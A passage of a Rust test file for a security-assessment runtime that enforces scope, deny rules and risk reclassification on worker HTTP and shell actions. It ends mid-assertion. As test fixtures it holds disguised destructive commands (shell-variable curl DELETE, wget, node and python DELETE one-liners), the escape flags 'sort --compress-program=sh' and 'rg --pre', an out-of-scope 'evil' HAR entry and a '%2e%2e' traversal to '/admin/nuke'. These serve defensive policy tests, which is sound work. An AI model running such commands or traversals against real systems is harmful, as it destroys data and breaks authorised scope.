        "unclaimed-app.azurewebsites.net"
    );

    let st = store.read_arc().unwrap();
    assert_eq!(
        st.artifacts[&dns_res.artifact_hash].media_type,
        holmes_kernel::DNS_LOOKUP_MEDIA_TYPE
    );
    assert_eq!(st.executions[&dns_res.execution_id].tool, "dns_lookup");

    // 3. External OSINT Host Transport Circuit Breaker trips after 2 timeouts and fast-fails 3rd call!
    broker.set_dns_override("crt.sh", vec!["93.184.216.34".parse().unwrap()]);
    for attempt in 1..=2 {
        let err = broker
            .http_request(
                ActorRole::Worker,
                "worker-1",
                HttpProbeRequest {
                    method: "GET".into(),
                    url: "http://crt.sh/?q=wild.example".into(),
                    timeout_secs: Some(1),
                    ..Default::default()
                },
            )
            .await
            .unwrap_err();
        assert!(
            matches!(err, RuntimeError::Http(_)),
            "attempt #{attempt} expected transport error, got {err:?}"
        );
    }
    assert_eq!(bh_accepts.load(Ordering::SeqCst), 2);

    let fast_start = std::time::Instant::now();
    let third_err = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: "http://crt.sh/?q=wild.example".into(),
                timeout_secs: Some(5),
                ..Default::default()
            },
        )
        .await
        .unwrap_err();
    let fast_elapsed = fast_start.elapsed();
    assert!(
        fast_elapsed < Duration::from_millis(20),
        "3rd OSINT call must fast-fail in < 20ms, took {fast_elapsed:?}"
    );
    assert_eq!(
        bh_accepts.load(Ordering::SeqCst),
        2,
        "circuit-broken 3rd OSINT call must open 0 new TCP connections"
    );
    match third_err {
        RuntimeError::Http(msg) => {
            assert!(
                msg.contains("circuit-broken") && msg.contains("dns_lookup"),
                "unexpected circuit breaker message: {msg}"
            );
        }
        other => panic!("expected RuntimeError::Http circuit-breaker error, got {other:?}"),
    }

    doh_srv.abort();
    bh_srv.abort();
}

#[tokio::test]
async fn slice_a2_runtime_http_batch_partitions_mixed_items_and_defaults_get() {
    let temp = tempfile::tempdir().unwrap();
    let (port, target) = spawn_ledger_target().await;
    let (other_port, other_target) = spawn_ledger_target().await;
    let store = CaseStore::new(temp.path().join("case-batch-part"));
    let policy = BoundaryPolicy {
        deny_rules: vec![ban_rule("ban-sms", "/sso/sendSms")],
        ..BoundaryPolicy::default()
    };
    store
        .open_case(
            "case-batch-part",
            "http_batch per-item partitioning",
            vec![TargetSpec::HostPort {
                host: "127.0.0.1".into(),
                port: Some(port),
                protocol: None,
            }],
            policy,
        )
        .unwrap();
    let (tx, _) = broadcast::channel::<RuntimeEvent>(128);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let origin = format!("http://127.0.0.1:{port}");

    let mixed_items = vec![
        (
            Some("valid-get".into()),
            role_request("GET", format!("{origin}/ok?slot=0"), None, None),
        ),
        (
            Some("needs-approval-post".into()),
            role_request("POST", format!("{origin}/ok"), None, Some(r#"{"x":1}"#)),
        ),
        (
            Some("oos-get".into()),
            role_request(
                "GET",
                format!("http://127.0.0.1:{other_port}/ok"),
                None,
                None,
            ),
        ),
        (
            Some("banned-path".into()),
            role_request("GET", format!("{origin}/sso/sendSms"), None, None),
        ),
        (
            Some("default-method-get".into()),
            role_request("", format!("{origin}/ok?slot=4"), None, None),
        ),
    ];

    let batch_res = broker
        .http_batch(ActorRole::Worker, "worker-1", mixed_items, 4, true)
        .await
        .unwrap();

    assert_eq!(batch_res.sent, 2, "2 valid GETs should execute");
    assert_eq!(batch_res.outcomes.len(), 5);
    assert_eq!(
        batch_res
            .outcomes
            .iter()
            .map(|o| o.index)
            .collect::<Vec<_>>(),
        vec![0, 1, 2, 3, 4]
    );

    assert_eq!(batch_res.outcomes[0].signal, EndpointSignal::Allowed);
    assert_eq!(batch_res.outcomes[0].status, Some(200));
    assert!(batch_res.outcomes[0].artifact_hash.is_some());

    assert_eq!(batch_res.outcomes[1].signal, EndpointSignal::NeedsApproval);
    assert_eq!(batch_res.outcomes[1].status, None);
    assert!(
        batch_res.outcomes[1]
            .error
            .as_deref()
            .unwrap_or("")
            .contains("requires interactive approval")
    );

    assert_eq!(batch_res.outcomes[2].signal, EndpointSignal::Denied);
    assert_eq!(batch_res.outcomes[2].status, None);

    assert_eq!(batch_res.outcomes[3].signal, EndpointSignal::Denied);
    assert!(
        batch_res.outcomes[3].execution_id.is_some(),
        "operator-banned batch item must record its Denied ExecutionRecord"
    );

    assert_eq!(batch_res.outcomes[4].method, "GET");
    assert_eq!(batch_res.outcomes[4].signal, EndpointSignal::Allowed);
    assert_eq!(batch_res.outcomes[4].status, Some(200));

    assert_eq!(target.seen.lock().unwrap().len(), 2);
    assert!(other_target.seen.lock().unwrap().is_empty());
}

#[tokio::test]
async fn slice_a2_runtime_browser_render_json_fast_path_without_chrome() {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = [0u8; 1024];
                let _ = stream.read(&mut buf).await;
                let body = r#"{"uid":42,"role":"auditor","feature":"fast_path"}"#;
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let store = open_ledger_case(&temp.path().join("case-br-fast"), "case-br-fast", port);
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let url = format!("http://127.0.0.1:{port}/api/v1/profile");

    let t0 = std::time::Instant::now();
    let res = broker
        .browser_render(ActorRole::Worker, "worker-1", &url, 5000)
        .await
        .unwrap();
    let elapsed = t0.elapsed();
    assert!(
        elapsed < Duration::from_secs(1),
        "JSON browser_render preflight fast-path must complete in < 1s without spawning Chrome, took {elapsed:?}"
    );
    assert_eq!(res.status, 200);
    assert!(res.body_preview.contains("\"uid\":42"));

    let st = store.read_arc().unwrap();
    assert_eq!(
        st.artifacts[&res.artifact_hash].media_type,
        "application/vnd.holmes.http+json"
    );
    assert!(
        st.target_measured_artifacts.contains(&res.artifact_hash),
        "browser_render fast-path HTTP artifact must enter target_measured_artifacts"
    );
    assert!(st.is_target_measured_artifact(&res.artifact_hash));

    srv.abort();
}

#[tokio::test]
async fn slice_a2_runtime_verify_finding_falsifies_uniform_origin_500_baseline() {
    use crate::{BlindJudgeDecision, BlindJudgePacket, BlindJudgeVerdict, SemanticTruthJudge};

    let prefix = r#"{"code":500,"error":"UNIFORM_ORIGIN_GATEWAY_FAULT","pad":""#;
    let suffix = r#""}"#;
    let pad_len = 6835usize - prefix.len() - suffix.len();
    let uniform_500_body = format!("{prefix}{}{suffix}", "X".repeat(pad_len));
    assert_eq!(uniform_500_body.len(), 6835);

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let body_srv = uniform_500_body.clone();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let b = body_srv.clone();
            tokio::spawn(async move {
                let mut buf = [0u8; 1024];
                let _ = stream.read(&mut buf).await;
                let resp = format!(
                    "HTTP/1.1 500 Internal Server Error\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{b}",
                    b.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let origin = format!("http://127.0.0.1:{port}");
    let store = CaseStore::new(temp.path().join("case-soft500"));
    store
        .open_case(
            "case-soft500",
            "TruthGate OriginResponseBaseline uniform 500 guard",
            vec![TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            }],
            BoundaryPolicy::authorized_assessment_default(),
        )
        .unwrap();
    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();

    // Trigger >= 3 distinct routes returning identical (500, 6835B) so OriginResponseBaseline auto-clusters.
    let mut last_art = String::new();
    for p in ["/api/route-a", "/api/route-b", "/api/route-c"] {
        let r = broker
            .http_request(
                ActorRole::Worker,
                "worker-1",
                HttpProbeRequest {
                    method: "GET".into(),
                    url: format!("{origin}{p}"),
                    ..Default::default()
                },
            )
            .await
            .unwrap();
        assert_eq!((r.status, r.body_len), (500, 6835));
        last_art = r.artifact_hash;
    }
    assert!(
        store
            .read_arc()
            .unwrap()
            .matches_origin_fault_baseline(&origin, 500, 6835)
    );

    struct BaselinePacketSpy {
        captured: Arc<std::sync::Mutex<Option<serde_json::Value>>>,
    }
    impl SemanticTruthJudge for BaselinePacketSpy {
        fn judge_model_label(&self) -> String {
            "baseline-spy-judge".into()
        }
        fn judge<'a>(
            &'a self,
            packet: &'a BlindJudgePacket,
        ) -> std::pin::Pin<
            Box<dyn std::future::Future<Output = crate::Result<BlindJudgeDecision>> + Send + 'a>,
        > {
            let val = serde_json::to_value(packet).unwrap();
            *self.captured.lock().unwrap() = Some(val);
            Box::pin(async move {
                Ok(BlindJudgeDecision {
                    verdict: BlindJudgeVerdict::Falsified,
                    reason: "Uniform 500 origin fault baseline".into(),
                    repair_hint: None,
                })
            })
        }
    }

    let captured_pkt = Arc::new(std::sync::Mutex::new(None));
    broker.set_semantic_judge(Some(Arc::new(BaselinePacketSpy {
        captured: Arc::clone(&captured_pkt),
    })));

    store
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-bogus-bac-500".into(),
                title: "Bogus BAC claiming 500 bypass".into(),
                class: FindingClass::BrokenAccessControl,
                severity_candidate: SeverityCandidate::High,
                cwe: Some("CWE-284".into()),
                target: format!("{origin}/api/admin/export"),
                summary: "Claimed auth bypass".into(),
                impact: "Unauthorized export".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: BTreeSet::new(),
                artifact_hashes: [last_art].into(),
                verification: VerificationSpec::HttpReplay {
                    method: "GET".into(),
                    url: format!("{origin}/api/admin/export"),
                    headers: BTreeMap::new(),
                    body: None,
                    expect_status: Some(500),
                    expect_body_contains: Some("UNIFORM_ORIGIN_GATEWAY_FAULT".into()),
                    expect_header_contains: None,
                    negative_control_url: None,
                    negative_control_method: None,
                    negative_control_headers: BTreeMap::new(),
                    negative_control_body: None,
                    negative_control_must_not_contain: None,
                    negative_control_must_not_contain_header: None,
                    object_id_location: None,
                    sentinel_object_id: None,
                },
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 0,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                base_severity_candidate: None,
                instances: Vec::new(),
            },
        )
        .unwrap();

    let receipt = broker
        .run_verification("verifier-soft500", None, "f-bogus-bac-500")
        .await
        .unwrap();
    assert_eq!(
        receipt.outcome,
        VerificationOutcome::Falsified,
        "{receipt:?}"
    );
    assert!(
        receipt.summary.contains("OriginResponseBaseline"),
        "expected OriginResponseBaseline diagnostic in summary: {}",
        receipt.summary
    );

    let pkt = captured_pkt
        .lock()
        .unwrap()
        .clone()
        .expect("BlindJudgePacket should be captured via original_wire_artifacts");
    let baselines = pkt["origin_fault_baselines"].as_array().unwrap();
    assert_eq!(baselines.len(), 1);
    assert_eq!(baselines[0]["origin"], origin);
    assert!(baselines[0]["distinct_5xx_paths"].as_u64().unwrap() >= 3);
    assert_eq!(baselines[0]["signatures"][0]["body_len"], 6835);

    srv.abort();
}

#[tokio::test]
async fn slice_a2_runtime_traffic_index_self_heal_har_import_scope_and_provenance_guard() {
    use crate::TrafficSearchQuery;

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let _ = stream.read(&mut buf).await;
                let body = r#"{"live_result":"ok","tenant_id":"t-100","token_echo":"VaultHarSecretKey_778899"}"#;
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nX-Backend-Node: n1\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let case_dir = temp.path().join("case-traffic-har");
    let store = CaseStore::new(&case_dir);
    let origin = format!("http://127.0.0.1:{port}");
    let mut policy = BoundaryPolicy::authorized_assessment_default();
    policy.deny_rules = vec![ban_rule("ban-nuke", "/admin/nuke")];
    policy.risk_rules.insert(
        holmes_kernel::RiskActionClass::NetworkWrite,
        holmes_kernel::RiskTier::Auto,
    );

    store
        .open_case(
            "case-traffic-har",
            "Sidecar traffic index + controlled HAR import",
            vec![TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            }],
            policy,
        )
        .unwrap();
    let targets_before = store.read_arc().unwrap().targets.clone();

    let (tx, _) = broadcast::channel::<RuntimeEvent>(64);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();

    broker
        .write_vault_auth_profiles(
            ActorRole::Operator,
            "operator",
            &serde_json::json!([{
                "role": "auditor",
                "origins": [origin.clone()],
                "headers": { "X-Api-Key": "VaultHarSecretKey_778899" }
            }])
            .to_string(),
            true,
        )
        .unwrap();

    // 1. Live wire HTTP exchange (`on_wire = true`, `provenance = "runtime"`).
    let live_resp = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/search?filter=active"),
                headers: BTreeMap::from([
                    ("Content-Type".into(), "application/json".into()),
                    ("X-Trace-Id".into(), "trace-live-1".into()),
                ]),
                body: Some(r#"{"query_key":"alpha"}"#.into()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(live_resp.status, 200);

    // 2. Non-Operator HAR import is denied; `strict = true` rejects mixed out-of-scope HAR before writing!
    let har_payload = serde_json::json!({
        "log": {
            "version": "1.2",
            "entries": [
                {
                    "role": "vip_buyer",
                    "request": {
                        "method": "POST",
                        "url": format!("{origin}/api/v2/orders?coupon=VIP2026"),
                        "headers": [
                            { "name": "Content-Type", "value": "application/json" },
                            { "name": "X-Har-Client", "value": "burp" }
                        ],
                        "postData": { "text": r#"{"sku_id":"S-99","quantity":1}"# }
                    },
                    "response": {
                        "status": 201,
                        "headers": [
                            { "name": "Content-Type", "value": "application/json" }
                        ],
                        "content": {
                            "size": 78,
                            "mimeType": "application/json",
                            "text": r#"{"order_id":9001,"secret_echo":"VaultHarSecretKey_778899","status":"created"}"#
                        }
                    }
                },
                {
                    "request": {
                        "method": "GET",
                        "url": format!("{origin}/static/logo.png"),
                        "headers": []
                    },
                    "response": {
                        "status": 200,
                        "headers": [{ "name": "Content-Type", "value": "image/png" }],
                        "content": { "size": 1024, "mimeType": "image/png", "text": "" }
                    }
                },
                {
                    "request": {
                        "method": "GET",
                        "url": "https://evil.out-of-scope.example/api/leak",
                        "headers": []
                    },
                    "response": {
                        "status": 200,
                        "headers": [{ "name": "Content-Type", "value": "application/json" }],
                        "content": { "size": 12, "mimeType": "application/json", "text": "{}" }
                    }
                },
                {
                    "request": {
                        "method": "GET",
                        "url": format!("{origin}/public/%2e%2e/admin/nuke"),
                        "headers": []
                    },
                    "response": {
                        "status": 200,
                        "headers": [{ "name": "Content-Type", "value": "application/json" }],
                        "content": { "size": 12, "mimeType": "application/json", "text": "{}" }
                    }
                }
            ]
        }
    });

    assert!(
        broker
            .import_har_traffic(
                ActorRole::Worker,
                "worker-1",
                &har_payload,
                false,
                Some("burp.har".into())
            )
            .is_err()
    );
    let artifacts_before_strict = store.read_arc().unwrap().artifacts.len();
    assert!(
        broker
            .import_har_traffic(
                ActorRole::Operator,
                "operator",
                &har_payload,
                true,
                Some("burp.har".into())
            )
            .is_err(),
        "strict=true must reject HAR containing out-of-scope or banned entries"
    );
    assert_eq!(
        store.read_arc().unwrap().artifacts.len(),
        artifacts_before_strict,
        "failed strict HAR import must write zero artifacts"
    );

    // 3. Non-strict controlled HAR import strips OOS & banned entries, skips static media, never expands Scope!
    let report = broker
        .import_har_traffic(
            ActorRole::Operator,
            "operator",
            &har_payload,
            false,
            Some("burp.har".into()),
        )
        .unwrap();
    assert_eq!(report.imported_count, 1);
    assert_eq!(report.skipped_static_count, 1);
    assert_eq!(report.stripped_out_of_scope_count, 1);
    assert_eq!(report.stripped_denied_count, 1);
    assert_eq!(report.artifact_hashes.len(), 1);
    assert_eq!(
        store.read_arc().unwrap().targets,
        targets_before,
        "import_har_traffic must NEVER expand CaseState.targets"
    );

    // 4. Sidecar `traffic_index.jsonl` indexes live + imported HAR traffic & redacts vault secrets in snippets!
    let all_hits = broker
        .search_traffic(&TrafficSearchQuery::default())
        .unwrap();
    assert_eq!(all_hits.total_matches, 2);

    let wire_only = broker
        .search_traffic(&TrafficSearchQuery {
            on_wire: Some(true),
            header_name: Some("x-trace-id".into()),
            param_name: Some("query_key".into()),
            ..Default::default()
        })
        .unwrap();
    assert_eq!(wire_only.total_matches, 1);
    assert_eq!(wire_only.hits[0].provenance, "runtime");
    assert!(
        !wire_only.hits[0]
            .snippet
            .contains("VaultHarSecretKey_778899")
    );

    let imported_only = broker
        .search_traffic(&TrafficSearchQuery {
            on_wire: Some(false),
            param_name: Some("coupon".into()),
            body_contains: Some("order_id".into()),
            ..Default::default()
        })
        .unwrap();
    assert_eq!(imported_only.total_matches, 1);
    assert_eq!(imported_only.hits[0].provenance, "imported_har");
    assert_eq!(imported_only.hits[0].role, "vip_buyer");
    assert_eq!(
        imported_only.hits[0].artifact_ref,
        format!("artifact:{}", report.artifact_hashes[0])
    );
    assert!(
        !imported_only.hits[0]
            .snippet
            .contains("VaultHarSecretKey_778899"),
        "search_traffic snippet must redact vault secret literals: {}",
        imported_only.hits[0].snippet
    );

    // 5. Byte-identical deterministic self-healing after deleting `logs/traffic_index.jsonl`!
    let index_path = store.logs_dir().join("traffic_index.jsonl");
    assert!(index_path.is_file());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(&index_path).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o600, "traffic_index.jsonl must be 0600 private");
    }
    let bytes_before = std::fs::read(&index_path).unwrap();
    std::fs::remove_file(&index_path).unwrap();
    assert!(!index_path.exists());

    let healed_search = broker
        .search_traffic(&TrafficSearchQuery::default())
        .unwrap();
    assert_eq!(healed_search.total_matches, 2);
    let bytes_after = std::fs::read(&index_path).unwrap();
    assert_eq!(
        bytes_before, bytes_after,
        "rebuilt traffic_index.jsonl must match incremental index byte-for-byte"
    );

    // 6. Provenance guard blocks `propose_finding` citing ONLY `imported_har` artifacts!
    let har_art = report.artifact_hashes[0].clone();
    let mk_finding = |id: &str, hashes: BTreeSet<String>| Finding {
        id: id.into(),
        title: "Order creation logic flaw".into(),
        class: FindingClass::BusinessLogicFlaw,
        severity_candidate: SeverityCandidate::Medium,
        cwe: Some("CWE-840".into()),
        target: format!("{origin}/api/v2/orders"),
        summary: "Coupon reuse".into(),
        impact: "Discount abuse".into(),
        remediation: None,
        hypothesis_id: None,
        primitive_ids: BTreeSet::new(),
        artifact_hashes: hashes,
        verification: VerificationSpec::HttpReplay {
            method: "GET".into(),
            url: format!("{origin}/api/v2/orders"),
            headers: BTreeMap::new(),
            body: None,
            expect_status: Some(200),
            expect_body_contains: Some("ok".into()),
            expect_header_contains: None,
            negative_control_url: None,
            negative_control_method: None,
            negative_control_headers: BTreeMap::new(),
            negative_control_body: None,
            negative_control_must_not_contain: None,
            negative_control_must_not_contain_header: None,
            object_id_location: None,
            sentinel_object_id: None,
        },
        status: FindingStatus::Candidate,
        proposed_by: "worker-1".into(),
        proposed_at_revision: 0,
        verifications: Vec::new(),
        signoff: None,
        granularity: holmes_kernel::FindingGranularity::EndpointLogic,
        root_cause_key: None,
        appends_to: None,
        base_severity_candidate: None,
        instances: Vec::new(),
    };

    let har_only_err = store
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            mk_finding("f-har-only", [har_art.clone()].into()),
        )
        .unwrap_err();
    assert!(
        har_only_err
            .to_string()
            .contains("target-measured artifact"),
        "imported_har-only finding must be rejected by ensure_target_measured_evidence: {har_only_err}"
    );

    // Combining `imported_har` with live `target_measured_artifacts` passes provenance admission!
    store
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            mk_finding("f-har-plus-live", [har_art, live_resp.artifact_hash].into()),
        )
        .unwrap();

    srv.abort();
}

#[tokio::test]
async fn issue_83_command_reclassification_matrix_operator_exemption_and_blake3_stdin_operators() {
    use crate::{classify_non_operator_command, reclassify_shell_action_class};
    use holmes_kernel::{GlobalOperatorLanguage, PlatformEvolutionStore, RiskTier};

    let temp = tempfile::tempdir().unwrap();
    let evo_dir = temp.path().join("platform/evolution");
    let evo = PlatformEvolutionStore::new(&evo_dir);
    evo.ensure_seeded().unwrap();

    let case_dir = temp.path().join("case-83-rt");
    let store = CaseStore::new(&case_dir);
    let mut strict_policy = BoundaryPolicy::default();
    strict_policy
        .risk_rules
        .insert(RiskActionClass::LocalAnalysis, RiskTier::Auto);
    strict_policy
        .risk_rules
        .insert(RiskActionClass::NetworkRead, RiskTier::Auto);
    strict_policy
        .risk_rules
        .insert(RiskActionClass::NetworkWrite, RiskTier::Deny);
    store
        .open_case(
            "case-83-rt",
            "Verify #83 Phase 0 command risk reclassification & Layer 1 stdin operators",
            vec![TargetSpec::WebOrigin {
                origin: "http://127.0.0.1:9".into(),
                notes: None,
            }],
            strict_policy.clone(),
        )
        .unwrap();

    let (tx, _) = broadcast::channel::<RuntimeEvent>(128);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx)
        .unwrap()
        .with_evolution_store(Some(evo.clone()));
    let ws = store.workspace_dir();

    // Seed local fixture files for read-only vs mutating script inspection.
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "sample.txt",
            b"alpha|beta\nbeta\n",
        )
        .unwrap();
    broker
        .fs_write(ActorRole::Worker, "worker-1", "a.json", b"{\"ok\":true}\n")
        .unwrap();
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "intents/int-1/legit_get.py",
            b"import urllib.request, holmes_http\n# author and token_url metadata\nreq = urllib.request.Request('http://127.0.0.1:9/robots.txt', method='GET')\nprint('READONLY_GET_OK')\n",
        )
        .unwrap();
    broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "intents/int-1/sneaky_mut.py",
            b"import requests as r\nM = 'DELETE'\nr.request(M, 'http://127.0.0.1:9/api/item/1')\n",
        )
        .unwrap();

    // 1. Dynamic & write HTTP commands declaring `LocalAnalysis` ALL escalate to `NetworkWrite` and get Denied!
    for (cmd, args, cwd) in [
        (
            "sh",
            vec![
                "-c".to_string(),
                "M=DELETE; curl -X\"$M\" http://127.0.0.1:9/api".to_string(),
            ],
            None,
        ),
        (
            "wget",
            vec![
                "--method=DELETE".to_string(),
                "http://127.0.0.1:9/api".to_string(),
            ],
            None,
        ),
        (
            "node",
            vec!["-e".to_string(), "fetch(url,{method:'DELETE'})".to_string()],
            None,
        ),
        (
            "python3",
            vec![
                "-c".to_string(),
                "import requests as r; r.request(M, 'http://127.0.0.1:9/api')".to_string(),
            ],
            None,
        ),
        (
            "python3",
            vec!["sneaky_mut.py".to_string()],
            Some("intents/int-1"),
        ),
    ] {
        assert_eq!(
            reclassify_shell_action_class(
                ActorRole::Worker,
                RiskActionClass::LocalAnalysis,
                &ws,
                cwd,
                cmd,
                &args,
                None,
            ),
            RiskActionClass::NetworkWrite,
            "expected NetworkWrite escalation for {cmd} {args:?}"
        );
        let denied = broker
            .exec_shell(
                ActorRole::Worker,
                "worker-1",
                ShellExecRequest {
                    command: cmd.into(),
                    args,
                    cwd: cwd.map(ToOwned::to_owned),
                    env: BTreeMap::new(),
                    stdin: None,
                    timeout_secs: 5,
                    action_class: RiskActionClass::LocalAnalysis,
                    target: None,
                    intent_id: Some("int-1".into()),
                    session_slot: None,
                },
            )
            .await
            .unwrap_err();
        assert!(matches!(denied, RuntimeError::Denied(_)), "{denied:?}");
    }

    // 2. Interpreters & escape flags (`awk`, `sed`, `sort --compress-program=sh`, `rg --pre=./tools/x.sh`, `python3`)
    //    escalate to `>= NetworkRead`!
    for (cmd, args) in [
        (
            "awk",
            vec!["{print $1}".to_string(), "sample.txt".to_string()],
        ),
        (
            "sed",
            vec!["-n".to_string(), "1p".to_string(), "sample.txt".to_string()],
        ),
        (
            "sort",
            vec![
                "--compress-program=sh".to_string(),
                "sample.txt".to_string(),
            ],
        ),
        (
            "rg",
            vec![
                "--pre=./tools/x.sh".to_string(),
                "alpha".to_string(),
                "sample.txt".to_string(),
            ],
        ),
        ("python3", vec!["-c".to_string(), "print(42)".to_string()]),
    ] {
        assert_eq!(
            classify_non_operator_command(&ws, None, cmd, &args, None),
            RiskActionClass::NetworkRead,
            "expected NetworkRead for {cmd} {args:?}"
        );
    }

    // 3. `grep 'a|b' sample.txt` and `jq . a.json` remain `LocalAnalysis` (do NOT over-escalate `|`)!
    assert_eq!(
        classify_non_operator_command(&ws, None, "grep 'alpha|beta' sample.txt", &[], None),
        RiskActionClass::LocalAnalysis
    );
    assert_eq!(
        classify_non_operator_command(
            &ws,
            None,
            "grep",
            &["alpha|beta".into(), "sample.txt".into()],
            None,
        ),
        RiskActionClass::LocalAnalysis
    );
    assert_eq!(
        classify_non_operator_command(&ws, None, "jq . a.json", &[], None),
        RiskActionClass::LocalAnalysis
    );

    // 4. Legitimate read-only GET script stays `NetworkRead` (`Auto`) and executes cleanly!
    let legit = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "python3".into(),
                args: vec!["legit_get.py".into()],
                cwd: Some("intents/int-1".into()),
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 10,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: Some("int-1".into()),
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(legit.exit_code, Some(0));
    assert!(legit.stdout_preview.contains("READONLY_GET_OK"));

    // 5. `ActorRole::Operator` (`run_shell`) is 100% exempt even when `NetworkRead` and `NetworkWrite` are `Deny`!
    let mut lockdown_policy = strict_policy.clone();
    lockdown_policy
        .risk_rules
        .insert(RiskActionClass::NetworkRead, RiskTier::Deny);
    let cur_rev = store.read_arc().unwrap().revision;
    store
        .update_policy(
            cur_rev,
            lockdown_policy,
            "lock down non-operator network classes",
        )
        .unwrap();

    let grep_local = broker
        .exec_shell(
            ActorRole::Worker,
            "worker-1",
            ShellExecRequest {
                command: "grep 'alpha|beta' sample.txt".into(),
                args: Vec::new(),
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 5,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(grep_local.exit_code, Some(0));

    let op_exempt = broker
        .exec_shell(
            ActorRole::Operator,
            "operator",
            ShellExecRequest {
                command: "python3".into(),
                args: vec![
                    "-c".into(),
                    "print('OPERATOR_SHELL_EXEMPT') # curl -X DELETE".into(),
                ],
                cwd: None,
                env: BTreeMap::new(),
                stdin: None,
                timeout_secs: 5,
                action_class: RiskActionClass::LocalAnalysis,
                target: None,
                intent_id: None,
                session_slot: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(op_exempt.exit_code, Some(0));
    assert!(op_exempt.stdout_preview.contains("OPERATOR_SHELL_EXEMPT"));

    // Restore default `NetworkRead => Auto` for global operator execution test.
    let cur_rev = store.read_arc().unwrap().revision;
    store
        .update_policy(cur_rev, strict_policy, "restore NetworkRead Auto")
        .unwrap();

    // 6. Global `operators/` execution via `stdin` + BLAKE3 tamper protection:
    evo.register_operator(
        ActorRole::Operator,
        "stdin-echo-op",
        GlobalOperatorLanguage::Python,
        "Verified read-only stdin operator test",
        RiskActionClass::NetworkRead,
        "import sys\nprint('GLOBAL_OP_STDIN_OK:' + ','.join(sys.argv[1:]))\n",
        None,
        true,
    )
    .unwrap();

    // Caller-supplied `stdin` is strictly rejected!
    let stdin_rejected = broker
        .run_global_operator(
            ActorRole::Worker,
            "worker-1",
            "stdin-echo-op",
            vec!["arg1".into()],
            Some("evil_stdin".into()),
            10,
            None,
            None,
        )
        .await
        .unwrap_err();
    assert!(
        matches!(stdin_rejected, RuntimeError::Denied(ref m) if m.contains("stdin")),
        "{stdin_rejected:?}"
    );

    // Valid BLAKE3-verified operator executes via `stdin` inside sandbox!
    let op_ok = broker
        .run_global_operator(
            ActorRole::Worker,
            "worker-1",
            "stdin-echo-op",
            vec!["alpha".into(), "beta".into()],
            None,
            10,
            None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(op_ok.exit_code, Some(0));
    assert!(
        op_ok
            .stdout_preview
            .contains("GLOBAL_OP_STDIN_OK:alpha,beta"),
        "{}",
        op_ok.stdout_preview
    );

    // Tampering 1 single byte in `operators/scripts/stdin-echo-op.py` immediately returns `Denied`!
    let script_path = evo.operators_scripts_dir().join("stdin-echo-op.py");
    let mut raw_bytes = std::fs::read(&script_path).unwrap();
    *raw_bytes.last_mut().unwrap() ^= 0x01;
    std::fs::write(&script_path, &raw_bytes).unwrap();

    let tampered_err = broker
        .run_global_operator(
            ActorRole::Worker,
            "worker-1",
            "stdin-echo-op",
            vec!["alpha".into()],
            None,
            10,
            None,
            None,
        )
        .await
        .unwrap_err();
    assert!(
